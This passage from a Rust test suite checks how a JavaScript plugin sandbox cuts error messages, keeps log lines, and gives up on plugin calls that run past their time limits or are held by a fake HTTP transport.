                kanso.log("cut:", game.title.slice(0, 6));
                return { text: game.title.slice(0, 6), whole: game.title };
              },
              commands: {
                fail: (context) => { throw new Error("no data for " + context.title.slice(0, 6)); },
                later: async (context) => { throw new Error("no data for " + context.title.slice(0, 6)); },
                parsed: () => JSON.parse('"\\ud83d"'),
              },
            });
        "#;
        let game = json!({"title": "Cats 🐈 & Dogs"});

        let output = fixture.run(code, "gameDetails", game.clone(), FakeTransport::offline()).expect("runs");
        assert_eq!(output.value, json!({"text": "Cats \u{fffd}", "whole": "Cats 🐈 & Dogs"}));
        assert_eq!(output.logs, ["cut: Cats \u{fffd}"]);
        let output = fixture.run(code, "commands.parsed", json!({}), FakeTransport::offline()).expect("runs");
        assert_eq!(output.value, json!("\u{fffd}"));

        // The author's own error, and where it happened, not one about the text
        for hook in ["commands.fail", "commands.later"] {
            let err = fixture.run(code, hook, game.clone(), FakeTransport::offline()).unwrap_err();
            assert_eq!(err.message, "Error: no data for Cats \u{fffd}", "{hook}");
            assert!(err.logs.iter().any(|line| line.contains("main.js")), "{hook}: {:?}", err.logs);
        }
    }

    #[test]
    fn a_chatty_plugin_keeps_its_last_log_lines() {
        let fixture = Fixture::new();
        let code = r#"
            kanso.plugin({
              gameDetails() {
                for (let i = 1; i <= 100; i++) kanso.log("step " + i);
                throw new Error("failed after step 100");
              },
            });
        "#;
        let err = fixture.run(code, "gameDetails", json!({}), FakeTransport::offline()).unwrap_err();
        assert_eq!(err.message, "Error: failed after step 100");
        assert_eq!(err.logs.len(), MAX_LOG_LINES);
        // The lines before the failure and where it happened: the first ones made room
        assert!(err.logs.last().is_some_and(|line| line.contains("main.js")), "{:?}", err.logs.last());
        assert!(err.logs.contains(&"step 100".to_string()));
        assert!(!err.logs.contains(&"step 1".to_string()));
    }

    #[test]
    fn an_error_while_the_plugin_loads_is_cut_like_one_of_a_hook() {
        let fixture = Fixture::new();
        for code in ["throw new Error('A'.repeat(100000));", "throw 'A'.repeat(100000);"] {
            let err = fixture.run(code, "gameDetails", json!({}), FakeTransport::offline()).unwrap_err();
            assert_eq!(err.message.chars().count(), 400, "{code}");
            assert!(err.message.contains("AAAA"), "{code}");
        }
        let hook = "kanso.plugin({ gameDetails() { throw new Error('A'.repeat(100000)); } });";
        let err = fixture.run(hook, "gameDetails", json!({}), FakeTransport::offline()).unwrap_err();
        assert_eq!(err.message.chars().count(), 400);
    }

    /// Waits for the given-up call of `plugin_id` to end, and fails instead of waiting for ever.
    fn wait_until_free(stuck: &StuckCalls, plugin_id: &str) {
        let started = Instant::now();
        while stuck.is_busy(plugin_id) {
            assert!(started.elapsed() < Duration::from_secs(30), "the call of {plugin_id} never ended");
            std::thread::sleep(Duration::from_millis(5));
        }
    }

    /// Holds each request whose URL has `/held` until the test lets go, 10 s at most: a build
    /// that waits for the request fails instead of hanging.
    fn held_transport() -> (Arc<FakeTransport>, std::sync::mpsc::Sender<()>) {
        let (let_go, held) = std::sync::mpsc::channel::<()>();
        let held = Mutex::new(held);
        let transport = FakeTransport::new(move |request| {
            if request.url.contains("/held") {
                let _ = held.lock().unwrap().recv_timeout(Duration::from_secs(10));
                return Err("the host let go".to_string());
            }
            ok_json(json!({}))
        });
        (transport, let_go)
    }

    #[test]
    fn a_stop_the_engine_swallows_is_given_up_after_the_limit_and_the_grace() {
        let mut fixture = Fixture::new();
        fixture.limits.time = Duration::from_millis(150);
        fixture.limits.grace = Duration::from_millis(150);
        // The stop raised inside the function given to `new Promise` only rejects that promise,
        // and the loop around it goes on. This one ends by its own clock after 2 s, so that no
        // thread outlives the test
        let code = r#"kanso.plugin({ gameDetails() {
            kanso.log("before the loop");
            kanso.storage.set("reached", true);
            const end = Date.now() + 2000;
            while (Date.now() < end) new Promise(() => { while (Date.now() < end) {} });
            return "ended by itself";
        } });"#;
        let started = Instant::now();
        let error = fixture.run(code, "gameDetails", json!({}), FakeTransport::offline()).unwrap_err();
        let waited = started.elapsed();
        assert_eq!(error.message, "the plugin took longer than 0 s and could not be stopped");
        assert_eq!(error.logs, ["before the loop"], "what it logged is kept");
        assert_eq!(error.storage, None, "what it stored is not");
        assert!(waited >= Duration::from_millis(300), "not before the limit and the grace: {waited:?}");
        assert!(waited < Duration::from_millis(1500), "not when the script ends: {waited:?}");
        assert!(fixture.stuck.is_busy("demo"), "its thread still runs");
        wait_until_free(&fixture.stuck, "demo");
    }

    #[test]
    fn a_request_its_host_holds_is_given_up_and_counted_until_it_returns() {
        let mut fixture = Fixture::new();
        fixture.limits.time = Duration::from_millis(150);
        fixture.limits.grace = Duration::from_millis(150);
        let (transport, let_go) = held_transport();
        let code = r#"kanso.plugin({ gameDetails() {
            kanso.log("asking");
            kanso.http.get("https://api.example.org/held");
            return "answered";
        } });"#;

        let started = Instant::now();
        let error = fixture.run(code, "gameDetails", json!({}), Arc::clone(&transport)).unwrap_err();
        let waited = started.elapsed();
        assert!(error.message.contains("could not be stopped"), "{}", error.message);
        assert_eq!(error.logs, ["asking"]);
        assert!(waited >= Duration::from_millis(300), "{waited:?}");
        assert!(waited < Duration::from_secs(5), "at the limit and the grace, not when the host lets go: {waited:?}");
        assert!(fixture.stuck.is_busy("demo"));
        assert!(!fixture.stuck.is_busy("other"), "counted for its own plugin only");

        // The host lets go: the call ends, and nothing is left counted
        let_go.send(()).unwrap();
        wait_until_free(&fixture.stuck, "demo");
        assert_eq!(transport.urls().len(), 1, "no request after the deadline");
    }

    #[test]
    fn two_given_up_calls_of_one_plugin_are_both_counted() {
        let mut fixture = Fixture::new();
        fixture.limits.time = Duration::from_millis(150);
        fixture.limits.grace = Duration::from_millis(150);
        let (first, let_first_go) = held_transport();
        let (second, let_second_go) = held_transport();
        let code = r#"kanso.plugin({ gameDetails() { kanso.http.get("https://api.example.org/held"); } });"#;
        std::thread::scope(|scope| {
            let one = scope.spawn(|| fixture.run(code, "gameDetails", json!({}), first));
            let two = scope.spawn(|| fixture.run(code, "gameDetails", json!({}), second));
            for call in [one, two] {
                let error = call.join().unwrap().unwrap_err();
                assert!(error.message.contains("could not be stopped"), "{}", error.message);
            }
        });
        assert!(fixture.stuck.is_busy("demo"));

        // The end of one leaves the plugin busy with the other
        let_first_go.send(()).unwrap();
        std::thread::sleep(Duration::from_millis(300));
        assert!(fixture.stuck.is_busy("demo"), "the second call still runs");
        let_second_go.send(()).unwrap();
        wait_until_free(&fixture.stuck, "demo");
    }

    #[test]
    fn calls_that_end_as_they_are_given_up_leave_nothing_counted() {
        let mut fixture = Fixture::new();
        fixture.limits.time = Duration::from_millis(10);
        fixture.limits.grace = Duration::from_millis(10);
        // Each call ends by its own clock within a few milliseconds of the moment its caller
        // gives up, on one side or the other. On a busy machine some are over before the
        // plugin's code starts: those fail the same way
        let code = r#"kanso.plugin({ gameDetails(game) {
            const end = Date.now() + 18 + game.i % 5;
            while (Date.now() < end) new Promise(() => { while (Date.now() < end) {} });
            return 1;
        } });"#;
        for i in 0..60 {
            let error = fixture.run(code, "gameDetails", json!({ "i": i }), FakeTransport::offline()).unwrap_err();
            assert!(error.message.contains("took longer"), "{}", error.message);
        }
        wait_until_free(&fixture.stuck, "demo");
    }

    #[test]
    fn what_ends_after_the_limit_is_no_answer_and_keeps_nothing() {
        let mut fixture = Fixture::new();
        fixture.limits.time = Duration::from_millis(150);
        fixture.limits.grace = Duration::from_secs(5);
        // A getter run while the result is read, kept going past the limit by a stop that the
        // function given to `new Promise` swallows
        let getter = r#"kanso.plugin({ gameDetails() {
            kanso.storage.set("late", 1);
            return { get v() {
                const end = Date.now() + 400;
                while (Date.now() < end) new Promise(() => { while (Date.now() < end) {} });
                return "late";
            } };
        } });"#;
        let error = fixture.run(getter, "gameDetails", json!({}), FakeTransport::offline()).unwrap_err();
        assert_eq!((error.message.as_str(), error.storage), ("the plugin took longer than 0 s", None));

        // A hook that fails at once, with no promise job, after a request that came back late
        let late = FakeTransport::new(|_| {
            std::thread::sleep(Duration::from_millis(400));
            Err("connection timed out".to_string())
        });
        let thrower = r#"kanso.plugin({ gameDetails() {
            kanso.storage.set("tried", 1);
            kanso.http.get("https://api.example.org/x");
        } });"#;
        let error = fixture.run(thrower, "gameDetails", json!({}), late).unwrap_err();
        assert_eq!((error.message.as_str(), error.storage), ("the plugin took longer than 0 s", None));
        assert!(!fixture.stuck.is_busy("demo"), "ended within the grace: not given up");

        // An error thrown by the plugin's top-level code, whose name is read past the limit:
        // the getter's loop runs in the function given to `new Promise`, which swallows the
        // stop, so the name comes back
        let slow_name = r#"const error = new Error("own");
            Object.defineProperty(error, "name", { get() {
                new Promise(() => { for (;;) {} });
                return "Chosen";
            } });
            throw error;"#;
        let error = fixture.run(slow_name, "gameDetails", json!({}), FakeTransport::offline()).unwrap_err();
        assert_eq!(error.message, "the plugin took longer than 0 s");

        // No time at all: over before the plugin's code starts
        fixture.limits.time = Duration::ZERO;
        let error = fixture.run("kanso.plugin({ gameDetails: () => 1 });", "gameDetails", json!({}), FakeTransport::offline());
        assert_eq!(error.unwrap_err().message, "the plugin took longer than 0 s");
    }

    #[test]
    fn a_call_whose_thread_dies_is_an_error_not_a_wait() {
        let mut fixture = Fixture::new();
        // Long enough that only the thread's end, never the wait, ends this call in time
        fixture.limits.time = Duration::from_secs(3);
        fixture.limits.grace = Duration::from_secs(3);
        // A hook that does not catch: rquickjs hands the panic back to the Rust side of the
        // call (a `try` around the request, or an async hook, would swallow it)
        let code = r#"kanso.plugin({ gameDetails() { kanso.log("asking"); kanso.http.get("https://api.example.org/x"); return 1; } });"#;
        let started = Instant::now();
        let error = fixture
            .run(code, "gameDetails", json!({}), FakeTransport::new(|_| panic!("the transport broke")))
            .unwrap_err();
        assert!(started.elapsed() < Duration::from_secs(3), "{:?}", started.elapsed());
        assert_eq!(error.message, "the plugin sandbox stopped unexpectedly: the transport broke");
        assert_eq!(error.logs, ["asking"]);
        assert!(!fixture.stuck.is_busy("demo"));
        let after = fixture.run("kanso.plugin({ gameDetails: () => 2 });", "gameDetails", json!({}), FakeTransport::offline());
        assert_eq!(after.expect("the next call runs").value, json!(2));
    }

    #[test]
    fn stuck_calls_are_counted_by_plugin_and_threads_named_after_it() {
        let stuck = StuckCalls::default();
        stuck.hold("demo");
        stuck.hold("demo");
        stuck.hold("other");
        stuck.release("demo");
        assert!(stuck.is_busy("demo") && stuck.is_busy("other"));
        stuck.release("demo");
        stuck.release("demo");
        assert!(!stuck.is_busy("demo") && stuck.is_busy("other"));

        assert_eq!(thread_name("demo-2"), "kanso-plugin:demo-2");
        assert_eq!(thread_name("a\0b"), "kanso-plugin:?");
        assert_eq!(thread_name(""), "kanso-plugin:?");
    }
}
